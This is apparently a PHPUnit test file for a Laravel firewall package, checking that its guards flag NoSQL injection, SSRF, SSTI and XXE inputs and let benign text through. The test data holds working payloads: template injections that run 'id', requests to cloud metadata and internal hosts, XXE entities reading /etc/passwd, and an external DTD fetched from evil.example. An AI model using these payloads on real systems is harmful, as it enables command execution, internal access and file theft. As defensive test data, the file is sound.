<?php

namespace Shieldwall\Firewall\Tests\Unit;

use Illuminate\Http\Request;
use PHPUnit\Framework\Attributes\DataProvider;
use Shieldwall\Firewall\Guards\NoSqlInjectionGuard;
use Shieldwall\Firewall\Guards\PatternGuard;
use Shieldwall\Firewall\Guards\SsrfGuard;
use Shieldwall\Firewall\Guards\SstiGuard;
use Shieldwall\Firewall\Guards\XxeGuard;
use Shieldwall\Firewall\Support\Settings;
use Shieldwall\Firewall\Tests\TestCase;

class AdvancedGuardsTest extends TestCase
{
    /** @return array<int, PatternGuard> */
    protected function guards(): array
    {
        return [new NoSqlInjectionGuard, new SsrfGuard, new SstiGuard, new XxeGuard];
    }

    protected function detect(Request $request): ?string
    {
        foreach ($this->guards() as $guard) {
            if ($violation = $guard->check($request, app(Settings::class))) {
                return $violation->type;
            }
        }

        return null;
    }

    public static function attacks(): array
    {
        return [
            // NoSQL
            [['user' => ['$ne' => '1']], 'nosql'],
            [['password' => ['$gt' => '']], 'nosql'],
            [['filter' => ['$where' => 'sleep(5000)']], 'nosql'],
            [['q' => '{"username": {"$regex": "^adm"}}'], 'nosql'],
            [['q' => "'; return this.password == 'x'; var a='"], 'nosql'],
            // SSRF
            [['url' => 'http://169.254.169.254/latest/meta-data/iam/'], 'ssrf'],
            [['url' => 'http://metadata.google.internal/computeMetadata/v1/'], 'ssrf'],
            [['url' => 'http://localhost:6379/'], 'ssrf'],
            [['url' => 'http://127.0.0.1/admin'], 'ssrf'],
            [['url' => 'https://user@10.0.0.5:8080/internal'], 'ssrf'],
            [['url' => 'http://192.168.1.1'], 'ssrf'],
            [['url' => 'http://[::1]:80/'], 'ssrf'],
            [['url' => 'http://2130706433/'], 'ssrf'],
            [['url' => 'http://0x7f000001/'], 'ssrf'],
            [['url' => 'gopher://127.0.0.1:25/_HELO'], 'ssrf'],
            [['url' => 'dict://internal:11211/stat'], 'ssrf'],
            [['url' => 'http://app.127.0.0.1.nip.io/'], 'ssrf'],
            // SSTI
            [['name' => '{{7*7}}'], 'ssti'],
            [['name' => "{{ ''.__class__.__mro__[1].__subclasses__() }}"], 'ssti'],
            [['name' => '{{ lipsum.__globals__.os.popen("id").read() }}'], 'ssti'],
            [['name' => '{{_self.env.registerUndefinedFilterCallback("exec")}}'], 'ssti'],
            [['name' => '${T(java.lang.Runtime).getRuntime().exec("id")}'], 'ssti'],
            [['name' => '${7*7}'], 'ssti'],
            [['name' => '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}'], 'ssti'],
            [['name' => '<%= system("id") %>'], 'ssti'],
            // XXE (form input)
            [['xml' => '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'], 'xxe'],
            [['xml' => '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>'], 'xxe'],
        ];
    }

    #[DataProvider('attacks')]
    public function test_attacks_are_detected(array $input, string $type): void
    {
        $this->assertSame($type, $this->detect(Request::create('/form', 'POST', $input)), json_encode($input));
    }

    public static function harmless(): array
    {
        return [
            [['url' => 'https://example.com/page?x=1']],
            [['url' => 'https://cdn.example.org/10.0.0.5.png']],
            [['comment' => 'Meet me at 10.0.0.5 tomorrow']],
            [['comment' => 'The price is $ne 10, or $gt 5 (typo)']],
            [['comment' => 'Use {{ name }} as a placeholder in the template']],
            [['comment' => 'It costs ${price} dollars']],
            [['comment' => 'Calculate 7*7 please']],
            [['comment' => 'I love <xml> and <!-- comments -->']],
            [['email' => 'localhost@example.com']],
            [['note' => 'Running on http://example.com:8080/localhost-guide']],
        ];
    }

    #[DataProvider('harmless')]
    public function test_harmless_input_is_allowed(array $input): void
    {
        $this->assertNull($this->detect(Request::create('/form', 'POST', $input)), json_encode($input));
    }

    public function test_xxe_in_raw_xml_body(): void
    {
        $body = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % ext SYSTEM "http://evil.example/x.dtd"> %ext;]><r/>';
        $request = Request::create('/soap', 'POST', server: ['CONTENT_TYPE' => 'application/xml'], content: $body);

        $violation = (new XxeGuard)->check($request, app(Settings::class));

        $this->assertNotNull($violation);
        $this->assertSame('(xml body)', $violation->field);
    }

    public function test_plain_xml_body_is_allowed(): void
    {
        $request = Request::create('/soap', 'POST', server: ['CONTENT_TYPE' => 'text/xml'], content: '<?xml version="1.0"?><order><id>5</id></order>');

        $this->assertNull((new XxeGuard)->check($request, app(Settings::class)));
    }

    public function test_nosql_operator_in_json_body(): void
    {
        $request = Request::create('/login', 'POST', server: ['CONTENT_TYPE' => 'application/json'], content: '{"email":"a@b.c","password":{"$ne":null}}');

        $this->assertSame('nosql', $this->detect($request));
    }
}
